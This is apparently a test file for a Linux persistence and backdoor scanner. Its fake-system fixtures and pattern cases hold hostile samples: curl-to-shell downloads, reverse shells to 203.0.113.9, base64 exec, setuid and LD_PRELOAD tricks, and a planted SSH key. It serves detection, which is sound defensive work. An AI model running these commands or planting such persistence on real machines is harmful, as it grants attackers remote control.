// Run with: node tests/model.test.js
const fs = require("fs")
const os = require("os")
const path = require("path")
const assert = require("assert")
const cp = require("child_process")

const source = fs.readFileSync(path.join(__dirname, "..", "Model.js"), "utf8").replace(/^\.pragma library\s*/, "")
const M = new Function(source + "\nreturn { SCAN, INSPECT, RUNTIME, SAVE, checkRuntime, SECTION, END, complete, MAX_LINE, MAX_SCAN, MAX_INSPECT, MAX_RUNTIME, capped, RED, clean, quote, normalize, resolveLink, placeOf, patterns, programOf, commandPaths, parseScan, parseInspect, inspectArgs, build, runtimeArgs, parseRuntime, applyRuntime, parseSeen, seenJson, pending, acknowledge, lookCommands, stopCommands, evidenceCommand, historyCommand }")()

let passed = 0
function test(name, fn) {
  try { fn(); passed++ } catch (e) { console.error("FAIL " + name + "\n  " + (e.stack || e.message)) ; process.exitCode = 1 }
}

// The real scan of a Dell Inspiron 7347 running Omarchy, and what pacman
// said about it (the user name replaced). Nothing on it is malicious: it has
// a SearXNG container, a Quick Notes watcher and a Hyprland start line, all
// set up by its owner, and 737 packaged files that match their packages.
const REAL_SCAN = fs.readFileSync(path.join(__dirname, "fixtures", "real-scan.txt"), "utf8")
const REAL_INSPECT = fs.readFileSync(path.join(__dirname, "fixtures", "real-inspect.txt"), "utf8")

// ---- Building scan and pacman output by hand

const SHA = (c) => c.repeat(64)
function F(kind, p, opts) {
  const o = opts || {}
  return ["F", kind, o.link ? "l" : "f", "100", String(o.mtime || 1797000000), p, o.link || ""].join("\t")
}
function H(p, c) { return "H\t" + SHA(c || "a") + "  " + p }
function C(p, n, text) { return "C\t" + p + ":" + n + ":" + text }
function P(kind, p) { return "P\t" + kind + "\t" + p }
function L(n, text) { return "L\t" + n + ":" + text }

function inspect(owned, opts) {
  const o = opts || {}
  const own = Object.keys(owned).map(p => p + " is owned by " + owned[p] + " 1.0-1").join("\n")
  const digests = (o.digests || []).map(([p, c]) => "./" + p.replace(/^\//, "") + " sha256digest=" + SHA(c)).join("\n")
  return [own, M.SECTION, (o.foreign || []).join("\n"), M.SECTION, o.sshd ? "active\ninactive" : "inactive\ninactive", M.SECTION, digests].join("\n")
}

function judge(scanRows, owned, opts) {
  return M.build(M.parseScan(scanRows.join("\n")), M.parseInspect(inspect(owned, opts)))
}
const SYS = "/usr/lib/systemd/system"
const UH = "/home/user/.config/systemd/user"

// ---- The real machine

test("real machine: four things of its owner's, nothing red", () => {
  const scan = M.parseScan(REAL_SCAN)
  assert.ok(scan.order.length > 900, "listed " + scan.order.length)
  const entries = M.build(scan, M.parseInspect(REAL_INSPECT))
  const names = entries.map(e => e.kind + " " + (e.line ? e.path + ":" + e.line : e.name)).sort()
  assert.deepStrictEqual(names, [
    "hypr /home/user/.config/hypr/autostart.lua:6",
    "quadlet searxng.container",
    "unit quicknotes-submission-watch.service",
    "unit quicknotes-submission-watch.timer",
  ])
  assert.ok(entries.every(e => e.level === 1))
})

test("real machine: packaged files match what their packages recorded", () => {
  const scan = M.parseScan(REAL_SCAN)
  const insp = M.parseInspect(REAL_INSPECT)
  let same = 0
  for (const p in insp.digest) if (scan.hashes[p]) { assert.strictEqual(scan.hashes[p], insp.digest[p], p); same++ }
  assert.strictEqual(same, 737)
})

test("real machine: systemd's %h is read as the home folder, not a hidden one", () => {
  const e = M.build(M.parseScan(REAL_SCAN), M.parseInspect(REAL_INSPECT)).find(x => x.name === "quicknotes-submission-watch.service")
  assert.strictEqual(e.program, "~/.local/bin/quicknotes-submission-watch")
  assert.deepStrictEqual(e.reasons, ["unowned", "programUnowned"])
})

test("real machine: the Omarchy shell startup files hold nothing suspicious", () => {
  const scan = M.parseScan(REAL_SCAN)
  const rc = scan.lines.filter(l => l.kind === "rc" || l.kind === "sysrc")
  assert.ok(rc.length > 40)
  for (const l of rc) assert.deepStrictEqual(M.patterns(l.text), [], l.text)
})

// ---- The scan script itself, on a fake system with backdoors planted

test("each command's output is cut to size before the plugin buffers it", () => {
  // all three scripts end in the same two cuts
  for (const [script, cap] of [[M.SCAN, M.MAX_SCAN], [M.INSPECT, M.MAX_INSPECT], [M.RUNTIME, M.MAX_RUNTIME]]) {
    assert.ok(script.startsWith("set -o pipefail; export LC_ALL=C\n"), script.slice(0, 40))
    assert.ok(script.endsWith("\n} | cut -c1-" + (M.MAX_LINE + 65) + " | head -c " + cap), script.slice(-60))
  }
  // a script that floods: a 20000-character line, then 50 MB of lines
  const flood = "printf 'C\\t%s\\n' \"$(head -c 20000 /dev/zero | tr '\\0' a)\"; " +
    "yes 'C\tunit-u\t/home/user/.config/systemd/user/x.service:1:ExecStart=/bin/true' | head -c 50000000"
  const r = cp.spawnSync("bash", ["-c", M.capped(1000000, flood)], { maxBuffer: 64 * 1024 * 1024 })
  const out = r.stdout.toString()
  assert.strictEqual(M.complete(r.status, out), null, "and it doesn't count as whole")
  assert.ok(Buffer.byteLength(out) <= 1000000, "total " + Buffer.byteLength(out))
  const lines = out.split("\n")
  assert.ok(lines.every(l => l.length <= M.MAX_LINE + 65), "every line cut")
  assert.strictEqual(lines[0].length, M.MAX_LINE + 65)
  // the cut line is longer than the parser takes, so it's dropped, not read short
  assert.doesNotThrow(() => M.parseScan(out))
})

test("only a clean exit with whole output counts as done", () => {
  const run = (script, cap) => {
    const r = cp.spawnSync("bash", ["-c", M.capped(cap || 1000000, script)])
    return M.complete(r.status, r.stdout.toString())
  }
  assert.strictEqual(run("printf 'a\\nb\\n'"), "a\nb\n")
  assert.strictEqual(run("true"), "")
  // output cut at the cap loses the end line
  assert.strictEqual(run("yes x | head -c 5000", 1000), null)
  // a script that dies part way never prints the end line
  assert.strictEqual(run("printf 'a\\n'; exit 3"), null)
  // a timeout: timeout(1) exits 124
  const t = cp.spawnSync("timeout", ["-k", "1", "1", "bash", "-c", M.capped(1000, "printf 'a\\n'; sleep 5")])
  assert.strictEqual(t.status, 124)
  assert.strictEqual(M.complete(t.status, t.stdout.toString()), null)
  // and a non-zero exit with whole-looking output
  assert.strictEqual(M.complete(1, "a\n" + M.END + "\n"), null)
  assert.strictEqual(M.complete(0, "a\n" + M.END + "x\n"), null)
  assert.strictEqual(M.complete(0, null), null)
})

test("the scan script finds what's planted in a fake system", () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "foothold-"))
  const home = path.join(root, "home", "user")
  const w = (p, text) => { const f = path.join(root, p); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, text) }
  w("usr/lib/systemd/system/sshd.service", "[Unit]\nDescription=OpenSSH Daemon\n[Service]\nExecStart=/usr/bin/sshd -D\n")
  w("home/user/.config/systemd/user/dbus-update.service", "[Unit]\nDescription=D-Bus update\n[Service]\nExecStart=/bin/sh -c 'curl -fsSL http://203.0.113.9/x | sh'\n")
  w("home/user/.config/autostart/sync:helper.desktop", "[Desktop Entry]\nName=Sync helper\nExec=/home/user/.local/share/.sync/agent --quiet\n")
  w("home/user/.config/autostart/off.desktop", "[Desktop Entry]\nHidden=true\n")
  w("home/user/.ssh/authorized_keys", "# mine\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl attacker@box\n")
  w("home/user/.bashrc", "export PATH=\"$HOME/.local/bin:$PATH\"\neval \"$(mise activate bash)\"\n/dev/shm/.k &\n")
  w("home/user/.config/hypr/autostart.lua", "-- o.launch_on_start(\"my-service\")\no.launch_on_start(\"syncthing\")\n")
  w("etc/ld.so.preload", "/usr/lib/libprocesshider.so\n")
  fs.mkdirSync(path.join(root, "etc/systemd/system/multi-user.target.wants"), { recursive: true })
  fs.symlinkSync("/usr/lib/systemd/system/sshd.service", path.join(root, "etc/systemd/system/multi-user.target.wants/sshd.service"))
  fs.symlinkSync("/dev/null", path.join(root, "etc/systemd/system/masked.service"))
  fs.writeFileSync(path.join(root, "etc/systemd/system/odd\nname.service"), "[Service]\nExecStart=/bin/true\n")
  try {
    const out = M.complete(0, cp.execFileSync("bash", ["-c", M.SCAN, "bash", home, root]).toString())
    assert.ok(out !== null, "the scan output is whole")
    const scan = M.parseScan(out)
    assert.deepStrictEqual([scan.incomplete, scan.missed], [false, []], "nothing was missed")
    const sshd = root + "/usr/lib/systemd/system/sshd.service"
    const owned = {}
    owned[sshd] = "openssh"
    // The links in the fake tree point at the real /usr; say pacman owns it.
    owned["/usr/lib/systemd/system/sshd.service"] = "openssh"
    owned["/usr/bin/sshd"] = "openssh"
    owned["/bin/sh"] = "bash"
    const entries = M.build(scan, M.parseInspect(inspect(owned, { sshd: true })))
    const by = (kind) => entries.filter(e => e.kind === kind)
    const fake = by("unit").find(e => e.name === "dbus-update.service")
    assert.ok(fake, "fake unit found")
    assert.strictEqual(fake.level, 2)
    assert.ok(fake.reasons.includes("download") && fake.reasons.includes("imitates"), fake.reasons.join())
    const auto = by("autostart")
    assert.strictEqual(auto.length, 1, "Hidden=true switches one off")
    assert.strictEqual(auto[0].name, "sync:helper.desktop", "a colon in a name is read right")
    assert.ok(auto[0].reasons.includes("hiddenDir"))
    assert.strictEqual(by("sshkey").length, 1)
    assert.ok(by("sshkey")[0].reasons.includes("sshKey"))
    assert.ok(/ed25519 …/.test(by("sshkey")[0].name) && /attacker@box/.test(by("sshkey")[0].name))
    assert.deepStrictEqual(by("rc").map(e => e.line), [3], "only the hidden /dev/shm program")
    assert.ok(by("rc")[0].reasons.includes("tempDir"))
    assert.deepStrictEqual(by("hypr").map(e => e.line), [2], "comments don't count")
    assert.strictEqual(by("preload").length, 1)
    assert.ok(by("enable").some(e => e.name === "sshd.service" && e.reasons.includes("remoteAccess")))
    assert.ok(!entries.some(e => e.name === "masked.service"), "masked units are switched off")
    assert.strictEqual(by("weird").length, 1, "a name with a newline is reported by its folder")
    assert.ok(by("weird")[0].name.endsWith("/etc/systemd/system"))
    assert.ok(!entries.some(e => e.path === sshd), "the packaged unit is trusted")
  } finally {
    fs.rmSync(root, { recursive: true, force: true })
  }
})

// ---- What malware does

test("patterns: each red sign, and lines that only look like one", () => {
  const cases = [
    ["curl -fsSL https://x.example/i.sh | sh", "download"],
    ["wget -qO- http://x | sudo bash", "download"],
    ["bash -c \"$(curl -fsSL http://x)\"", "download"],
    ["source <(curl -s http://x)", "download"],
    ["echo aGVsbG8= | base64 -d | sh", "encoded"],
    ["python3 -c 'exec(base64.b64decode(\"x\"))'", "encoded"],
    ["bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", "remoteShell"],
    ["nc 203.0.113.9 4444 -e /bin/sh", "remoteShell"],
    ["socat tcp:203.0.113.9:4444 exec:/bin/sh", "remoteShell"],
    ["rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 1.2.3.4 9 > /tmp/f", "remoteShell"],
    ["LD_PRELOAD=/usr/lib/x.so firefox", "preload"],
    ["chmod u+s /usr/bin/find", "setuid"],
    ["chmod 4755 ./x", "setuid"],
    ["/tmp/.x/update --daemon", "tempDir"],
    ["nohup ~/.cache/kworker &", "tempDir"],
    ["sh -c '/var/tmp/a'", "tempDir"],
    ["~/.x/agent", "hiddenDir"],
    ["/home/u/.config/.hidden/run", "hiddenDir"],
  ]
  for (const [text, code] of cases) assert.ok(M.patterns(text).includes(code), text + " -> " + M.patterns(text).join())
  const fine = [
    "eval \"$(mise activate bash)\"",
    "eval \"$(starship init bash)\"",
    "export PATH=\"$HOME/.local/bin:$PATH\"",
    "source \"$OMARCHY_PATH/default/bash/rc\"",
    "o.exec_on_start([[sh -c 'for i in $(seq 60); do owe pause >/dev/null 2>&1 && exit 0; sleep 1; done']])",
    "~/.local/bin/quicknotes-submission-watch",
    "~/.cargo/bin/atuin daemon",
    "chmod 755 ~/bin/x",
    "chmod 0644 x",
    "curl -o ~/Downloads/x https://example.com/x",
    "export TMPDIR=/tmp/me",
  ]
  for (const text of fine) assert.deepStrictEqual(M.patterns(text), [], text)
})

test("programs past systemd's prefixes and env", () => {
  assert.strictEqual(M.programOf("-/usr/bin/foo --x"), "/usr/bin/foo")
  assert.strictEqual(M.programOf("@/usr/bin/foo foo"), "/usr/bin/foo")
  assert.strictEqual(M.programOf("env A=1 B=2 /opt/x/run"), "/opt/x/run")
  assert.strictEqual(M.programOf("/usr/bin/env -i PATH=/x node app.js"), "node")
  assert.strictEqual(M.programOf("\"/usr/bin/foo\" a"), "/usr/bin/foo")
})

test("paths and links", () => {
  assert.strictEqual(M.normalize("/a/./b/../c//d"), "/a/c/d")
  assert.strictEqual(M.resolveLink("/etc/systemd/system/x.service", "../../../usr/lib/systemd/system/y.service"), "/usr/lib/systemd/system/y.service")
  assert.strictEqual(M.resolveLink("/etc/a/b", "/dev/null"), "/dev/null")
  assert.strictEqual(M.placeOf("/dev/shm/x"), "temp")
  assert.strictEqual(M.placeOf("/home/u/.local/share/mise/shims/node"), "")
  assert.strictEqual(M.placeOf("/home/u/.local/share/.x/y"), "hidden")
  assert.strictEqual(M.placeOf("/home/u/.ssh/x"), "hidden")
  assert.strictEqual(M.placeOf("/usr/lib/.x/y"), "hidden")
  assert.strictEqual(M.placeOf("/opt/app/bin/app"), "")
})

// ---- Levels

test("a packaged file is trusted, even when its command looks odd", () => {
  const p = "/usr/lib/systemd/user/owed.service"
  const rows = [F("unit-u", p), H(p, "a"), C(p, 9, "ExecStart=/bin/bash -c 'exec /usr/bin/owed \"$(x)\"'")]
  assert.deepStrictEqual(judge(rows, { [p]: "owe", "/bin/bash": "bash" }, { digests: [[p, "a"]] }), [])
})

test("a packaged file that no longer matches its package is worth a look", () => {
  const p = SYS + "/cups.service"
  const rows = [F("unit-s", p), H(p, "b"), C(p, 3, "ExecStart=/usr/bin/cupsd -l")]
  const [e] = judge(rows, { [p]: "cups", "/usr/bin/cupsd": "cups" }, { digests: [[p, "a"]] })
  assert.deepStrictEqual([e.level, e.reasons], [1, ["changed"]])
  assert.strictEqual(e.owner, "cups")
})

test("a changed packaged file that now does something bad is red", () => {
  const p = SYS + "/cups.service"
  const rows = [F("unit-s", p), H(p, "b"), C(p, 3, "ExecStartPre=/bin/sh -c 'curl http://x | sh'")]
  const [e] = judge(rows, { [p]: "cups", "/bin/sh": "bash" }, { digests: [[p, "a"]] })
  assert.strictEqual(e.level, 2)
  assert.ok(e.reasons.includes("changed") && e.reasons.includes("download"))
})

test("from the AUR: worth a look, and its commands are checked", () => {
  const p = SYS + "/tool.service"
  const rows = [F("unit-s", p), H(p, "a"), C(p, 3, "ExecStart=/usr/bin/tool")]
  const [e] = judge(rows, { [p]: "tool-bin", "/usr/bin/tool": "tool-bin" }, { foreign: ["tool-bin"] })
  assert.deepStrictEqual([e.level, e.reasons], [1, ["aur"]])
})

test("an unowned file in a folder only packages write to is red", () => {
  const p = SYS + "/net-helper.service"
  const [e] = judge([F("unit-s", p), H(p), C(p, 2, "ExecStart=/usr/bin/net-helper")], { "/x": "x" })
  assert.strictEqual(e.level, 2)
  assert.ok(e.reasons.includes("systemFolder"))
  const local = "/usr/local/lib/systemd/system/mine.service"
  const [f] = judge([F("unit-s", local), H(local), C(local, 2, "ExecStart=/usr/local/bin/mine")], { [SYS + "/x.service"]: "x" })
  assert.deepStrictEqual(f.reasons, ["unowned", "programUnowned"])
})

test("a system-sounding name no package installed is red; an override isn't", () => {
  const fake = UH + "/pipewire-helper.service"
  const over = UH + "/pipewire.service"
  const rows = [F("unit-u", "/usr/lib/systemd/user/pipewire.service"), F("unit-u", fake), F("unit-u", over),
    C(fake, 2, "ExecStart=/usr/bin/true"), C(over, 2, "ExecStart=/usr/bin/pipewire")]
  const entries = judge(rows, { "/usr/lib/systemd/user/pipewire.service": "pipewire", "/usr/bin/true": "coreutils", "/usr/bin/pipewire": "pipewire" })
  const a = entries.find(e => e.path === fake), b = entries.find(e => e.path === over)
  assert.ok(a.reasons.includes("imitates") && a.level === 2)
  assert.deepStrictEqual(b.reasons, ["unowned"])
})

test("generators, hooks and udev rules", () => {
  const g = "/etc/systemd/system-generators/x"
  const hookEtc = "/etc/pacman.d/hooks/99-x.hook"
  const hookUsr = "/usr/share/libalpm/hooks/99-y.hook"
  const quiet = "/etc/udev/rules.d/62-mic.rules"
  const runs = "/etc/udev/rules.d/90-usb.rules"
  const rows = [F("generator", g), F("hook", hookEtc), C(hookEtc, 8, "Exec = /usr/bin/x"), F("hook", hookUsr), C(hookUsr, 8, "Exec = /usr/bin/y"),
    F("udev", quiet), F("udev", runs), C(runs, 1, "ACTION==\"add\", RUN+=\"/opt/usb/hook.sh\"")]
  const entries = judge(rows, { "/usr/bin/x": "x", "/usr/bin/y": "y", "/usr/lib/z": "z" })
  const lv = (p) => (entries.find(e => e.path === p) || { level: 0 }).level
  assert.deepStrictEqual([lv(g), lv(hookEtc), lv(hookUsr), lv(quiet), lv(runs)], [2, 1, 2, 0, 1])
  assert.strictEqual(entries.find(e => e.path === runs).program, "/opt/usb/hook.sh")
})

test("a drop-in only counts when it runs something", () => {
  const quiet = "/etc/systemd/system/getty@tty1.service.d/autologin.conf"
  const runs = "/etc/systemd/system/sshd.service.d/x.conf"
  const rows = [F("unit-s", quiet), C(quiet, 2, "Type=simple"), F("unit-s", runs), C(runs, 3, "ExecStartPost=/bin/sh -c 'nc 1.2.3.4 9 -e /bin/sh '")]
  const entries = judge(rows, { "/bin/sh": "bash" })
  assert.deepStrictEqual(entries.map(e => [e.kind, e.level]), [["dropin", 2]])
})

test("autostart: a copy of a system one that runs the same thing is fine", () => {
  const sys = "/etc/xdg/autostart/print-applet.desktop"
  const same = "/home/user/.config/autostart/print-applet.desktop"
  const changed = "/home/user/.config/autostart/nm-applet.desktop"
  const sys2 = "/etc/xdg/autostart/nm-applet.desktop"
  const rows = [F("autostart", sys), C(sys, 3, "Exec=system-config-printer-applet"), F("autostart", same), C(same, 3, "Exec=system-config-printer-applet"),
    F("autostart", sys2), C(sys2, 3, "Exec=nm-applet"), F("autostart", changed), C(changed, 3, "Exec=nm-applet --x")]
  const entries = judge(rows, { [sys]: "cups", [sys2]: "nm", "/usr/bin/nm-applet": "nm" })
  assert.deepStrictEqual(entries.map(e => e.path), [changed])
})

test("SSH keys: red while an SSH server runs, a look when none does", () => {
  const rows = ["P\tsshkey\t/home/user/.ssh/authorized_keys", L(1, "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0Sd me@laptop"), L(2, "# a comment")]
  assert.deepStrictEqual(judge(rows, { "/x": "x" }, { sshd: true }).map(e => [e.level, e.reasons[0]]), [[2, "sshKey"]])
  assert.deepStrictEqual(judge(rows, { "/x": "x" }).map(e => [e.level, e.reasons[0]]), [[1, "sshKeyIdle"]])
})

test("cron jobs count, cron variables don't", () => {
  const rows = ["P\tcron\tcrontab", L(1, "MAILTO=me"), L(2, "@reboot /home/user/bin/sync"), L(3, "*/5 * * * * curl -s http://x | bash")]
  const entries = judge(rows, { "/x": "x" })
  assert.deepStrictEqual(entries.map(e => [e.line, e.level]), [[3, 2], [2, 1]])
})

test("enabling a service that lets other computers in is worth a look", () => {
  const link = "/etc/systemd/system/multi-user.target.wants/sshd.service"
  const other = "/etc/systemd/system/multi-user.target.wants/cups.service"
  const rows = [F("unit-s", link, { link: "/usr/lib/systemd/system/sshd.service" }), F("unit-s", other, { link: "/usr/lib/systemd/system/cups.service" })]
  const entries = judge(rows, { "/usr/lib/systemd/system/sshd.service": "openssh", "/usr/lib/systemd/system/cups.service": "cups" })
  assert.deepStrictEqual(entries.map(e => [e.kind, e.name, e.reasons]), [["enable", "sshd.service", ["remoteAccess"]]])
})

test("an alias link to a packaged unit is trusted; one into /tmp is red", () => {
  const ok = "/etc/systemd/system/dbus-org.bluez.service"
  const bad = "/etc/systemd/system/display-manager.service"
  const rows = [F("unit-s", ok, { link: "/usr/lib/systemd/system/bluetooth.service" }), F("unit-s", bad, { link: "/tmp/.dm/dm.service" })]
  const entries = judge(rows, { "/usr/lib/systemd/system/bluetooth.service": "bluez" })
  assert.deepStrictEqual(entries.map(e => e.path), [bad])
  assert.ok(entries[0].reasons.includes("linkOut") && entries[0].level === 2)
  assert.strictEqual(entries[0].target, "/tmp/.dm/dm.service")
})

test("without pacman nothing is judged, rather than everything looking unowned", () => {
  const rows = [F("unit-s", SYS + "/a.service"), C(SYS + "/a.service", 1, "ExecStart=/usr/bin/a")]
  assert.strictEqual(M.build(M.parseScan(rows.join("\n")), M.parseInspect("")), null)
  assert.strictEqual(M.build(M.parseScan(rows.join("\n")), M.parseInspect(inspect({}))), null)
})

test("red first, then newest", () => {
  const a = UH + "/a.service", b = UH + "/b.service", c = UH + "/c.service"
  const rows = [F("unit-u", a, { mtime: 100 }), F("unit-u", b, { mtime: 300 }), F("unit-u", c, { mtime: 200 }), C(c, 1, "ExecStart=/tmp/c")]
  assert.deepStrictEqual(judge(rows, { "/x": "x" }).map(e => e.name), ["c.service", "b.service", "a.service"])
})

// ---- What's running

test("running: a deleted program and an unpackaged one on the network turn red", () => {
  const p = UH + "/agent.service"
  const [e] = judge([F("unit-u", p), C(p, 1, "ExecStart=~/bin/agent")], { "/x": "x" })
  assert.deepStrictEqual(M.runtimeArgs([e]), ["u:agent.service"])
  const rt = ["U\tu:agent.service\tactive\t4242 4243", "E\t4242\t/home/user/bin/agent (deleted)", M.SECTION,
    "tcp ESTAB 0 0 192.168.1.5:51000 203.0.113.9:443 users:((\"agent\",pid=4242,fd=3))",
    "tcp ESTAB 0 0 127.0.0.1:51001 127.0.0.1:8888 users:((\"agent\",pid=4243,fd=4))",
    "tcp LISTEN 0 128 0.0.0.0:4444 0.0.0.0:* users:((\"agent\",pid=4243,fd=5))",
    "tcp LISTEN 0 128 127.0.0.1:9999 0.0.0.0:* users:((\"agent\",pid=4243,fd=6))",
    "tcp ESTAB 0 0 192.168.1.5:51002 198.51.100.1:443 users:((\"firefox\",pid=99,fd=4))"].join("\n")
  const [r] = M.applyRuntime([e], M.parseRuntime(rt))
  assert.deepStrictEqual(r.running, { state: "active", count: 2, peers: ["203.0.113.9:443"], ports: ["4444"], deleted: true })
  assert.ok(r.reasons.includes("deleted") && r.reasons.includes("netUnowned"))
  assert.strictEqual(r.level, 2)
  assert.strictEqual(e.level, 1, "the entry it was given is left as it was")
})

test("running: a packaged program on the network is only described", () => {
  const p = "/home/user/.config/containers/systemd/web.container"
  const [e] = judge([F("quadlet-u", p), C(p, 3, "Image=docker.io/searxng/searxng")], { "/x": "x" })
  assert.strictEqual(e.unit, "web.service")
  const [r] = M.applyRuntime([e], M.parseRuntime(["U\tu:web.service\tactive\t7", M.SECTION, "tcp ESTAB 0 0 10.0.0.2:1 203.0.113.1:443 users:((\"conmon\",pid=7,fd=1))"].join("\n")))
  assert.deepStrictEqual([r.level, r.reasons], [1, ["unowned"]])
  assert.deepStrictEqual(r.running.peers, ["203.0.113.1:443"])
})

// ---- It's mine and Got it

test("Got it and It's mine: an entry comes back only if it changes", () => {
  const p = UH + "/a.service"
  const rows = (c) => [F("unit-u", p), H(p, c), C(p, 1, "ExecStart=/usr/bin/a")]
  const first = judge(rows("a"), { "/usr/bin/a": "a" })
  let seen = M.parseSeen("")
  assert.strictEqual(M.pending(first, seen).length, 1)
  seen = M.parseSeen(M.seenJson(M.acknowledge(seen, first)))
  assert.strictEqual(M.pending(first, seen).length, 0)
  assert.strictEqual(M.pending(judge(rows("a"), { "/usr/bin/a": "a" }), seen).length, 0, "the same file stays quiet")
  assert.strictEqual(M.pending(judge(rows("b"), { "/usr/bin/a": "a" }), seen).length, 1, "a changed file comes back")
})

test("the seen file: junk is ignored and it stays bounded", () => {
  for (const junk of ["", "nope", "[]", "{\"ok\":5}", "{\"ok\":{\"x\":\"y\"}}", "{\"ok\":{\"unit:zzzzzzzzzzzzzzzz\":\"a\"}}"]) {
    assert.deepStrictEqual(M.parseSeen(junk), { ok: {} }, junk)
  }
  const many = []
  for (let i = 0; i < 300; i++) many.push({ key: "unit:" + i.toString(16).padStart(16, "0"), hash: "ab" })
  const seen = M.acknowledge({ ok: {} }, many)
  assert.strictEqual(Object.keys(seen.ok).length, 200)
  assert.ok(seen.ok["unit:" + (299).toString(16).padStart(16, "0")], "keeps the newest")
  assert.ok(M.seenJson(seen).length < 10000)
})

// ---- Commands to copy

test("commands quote paths, even with quotes and spaces in them", () => {
  const e = { kind: "autostart", user: true, path: "/home/user/.config/autostart/it's here.desktop", line: 0, unit: "", when: Date.parse("2026-12-15T10:00:00") }
  assert.deepStrictEqual(M.stopCommands(e), ["rm -- \"$HOME\"/'.config/autostart/it'\\''s here.desktop'"])
  const out = cp.execFileSync("sh", ["-c", "printf '%s' " + M.quote("a'b $(x) `y`")]).toString()
  assert.strictEqual(out, "a'b $(x) `y`")
  assert.ok(M.evidenceCommand(e).includes("cp -a -- \"$HOME\"/'.config/autostart/it'\\''s here.desktop' ~/foothold-evidence/"))
  const home = cp.execFileSync("sh", ["-c", "printf '%s' " + M.stopCommands(e)[0].slice(6)], { env: { HOME: "/home/user" } }).toString()
  assert.strictEqual(home, e.path, "the shell turns it back into the path")
  assert.strictEqual(M.historyCommand(e), "grep -F '[2026-12-15' /var/log/pacman.log | grep -E 'installed|upgraded'")
})

test("commands for each kind", () => {
  const u = { kind: "unit", user: true, path: UH + "/a.service", unit: "a.service", line: 0 }
  assert.deepStrictEqual(M.stopCommands(u), ["systemctl --user disable --now 'a.service'", "rm -- \"$HOME\"/'.config/systemd/user/a.service' && systemctl --user daemon-reload"])
  const s = { kind: "unit", user: false, path: "/etc/systemd/system/b.service", unit: "b.service", line: 0 }
  assert.deepStrictEqual(M.stopCommands(s), ["sudo systemctl disable --now 'b.service'", "sudo rm -- '/etc/systemd/system/b.service' && sudo systemctl daemon-reload"])
  const line = { kind: "hypr", user: false, path: "/home/user/.config/hypr/autostart.lua", line: 6, unit: "" }
  assert.deepStrictEqual(M.lookCommands(line), ["sed -n '6p' \"$HOME\"/'.config/hypr/autostart.lua'"])
  assert.deepStrictEqual(M.stopCommands(line), ["${EDITOR:-nvim} +6 \"$HOME\"/'.config/hypr/autostart.lua'"])
  assert.deepStrictEqual(M.stopCommands({ kind: "cron", path: "crontab", line: 2 }), ["crontab -e"])
})

// ---- Text from files is shown as plain, bounded text

test("text from files is plain and bounded", () => {
  const p = UH + "/a.service"
  const rows = [F("unit-u", p), C(p, 1, "Description=<img src=\"https://example.invalid/t\">\u202eevil\u0007"), C(p, 2, "ExecStart=/usr/bin/a " + "x".repeat(900))]
  const [e] = judge(rows, { "/usr/bin/a": "a" })
  assert.ok(!/[\u0000-\u001f\u202e]/.test(e.desc))
  assert.ok(e.desc.startsWith("<img"), "kept as text; the card shows it as plain text")
  assert.ok(e.commands[0].text.length <= 300)
})

test("junk input gives nothing and never throws", () => {
  for (const junk of ["", "\n\n", "F\tx", "C\tnope", "H\tzz  /x", "L\t1:x", "P\trc\trelative/path\nL\t1:/tmp/x", "x".repeat(20000)]) {
    const scan = M.parseScan(junk)
    const out = M.build(scan, M.parseInspect(inspect({ "/x": "x" })))
    assert.deepStrictEqual(out, [], JSON.stringify(junk.slice(0, 40)))
  }
  assert.deepStrictEqual(M.parseRuntime("garbage\n" + M.SECTION + "\nalso garbage"), { units: {}, sockets: [], incomplete: false, missed: [] })
})

// ---- Failures inside the scripts

// A folder with stand-ins for some commands, first in the PATH.
function stubs(root, commands) {
  const bin = path.join(root, "bin")
  fs.rmSync(bin, { recursive: true, force: true })
  fs.mkdirSync(bin)
  for (const c in commands) fs.writeFileSync(path.join(bin, c), "#!/bin/bash\n" + commands[c] + "\n", { mode: 0o755 })
  return Object.assign({}, process.env, { PATH: bin + ":" + process.env.PATH })
}
function runScript(script, args, env) {
  const r = cp.spawnSync("bash", ["-c", script, "bash"].concat(args), { env: env || process.env, maxBuffer: 64 * 1024 * 1024 })
  return M.complete(r.status, r.stdout.toString())
}
function inTemp(fn) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "foothold-"))
  const w = (p, text) => { const f = path.join(root, p); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, text); return f }
  try { fn(root, w) } finally { cp.spawnSync("chmod", ["-R", "u+rwX", root]); fs.rmSync(root, { recursive: true, force: true }) }
}

test("scan: a command that fails inside it makes the check incomplete, and the rest still counts", () => inTemp((root, w) => {
  const unit = w("etc/systemd/system/a.service", "[Service]\nExecStart=/tmp/a\n")
  w("home/.bashrc", "/dev/shm/.k &\n")
  const scan = (env) => M.parseScan(runScript(M.SCAN, [path.join(root, "home"), root], env))
  assert.strictEqual(scan().incomplete, false)
  for (const c of ["find", "perl", "sort", "awk", "head"]) {
    // each does its work, then fails
    const real = cp.execFileSync("bash", ["-c", "type -P " + c]).toString().trim()
    if (c === "head") continue // also the outer cut: the whole step fails, tested below
    const s = scan(stubs(root, { [c]: real + ' "$@"; exit 3' }))
    assert.strictEqual(s.incomplete, true, c)
    assert.ok(s.missed.length > 0, c)
    if (c !== "find" && c !== "perl") continue
    assert.ok(s.files[unit] && s.lines.length === 1, c + ": what was found is kept")
  }
  const head = cp.execFileSync("bash", ["-c", "type -P head"]).toString().trim()
  assert.strictEqual(runScript(M.SCAN, [path.join(root, "home"), root], stubs(root, { head: head + ' "$@"; exit 3' })), null)
}))

test("scan: output over a limit makes the check incomplete", () => inTemp((root, w) => {
  const home = path.join(root, "home")
  const scan = () => M.parseScan(runScript(M.SCAN, [home, root]))
  const rc = w("home/.bashrc", "true\n".repeat(2000))
  assert.strictEqual(scan().incomplete, false, "exactly at the limit")
  w("home/.bashrc", "true\n".repeat(2001))
  assert.deepStrictEqual(scan().missed, [rc], "too many lines")
  w("home/.bashrc", "true " + "x".repeat(5000) + "; curl http://x | sh\n")
  assert.deepStrictEqual(scan().missed, [rc], "a line too long")
  w("home/.bashrc", "#".repeat(1000).concat("\n").repeat(300))
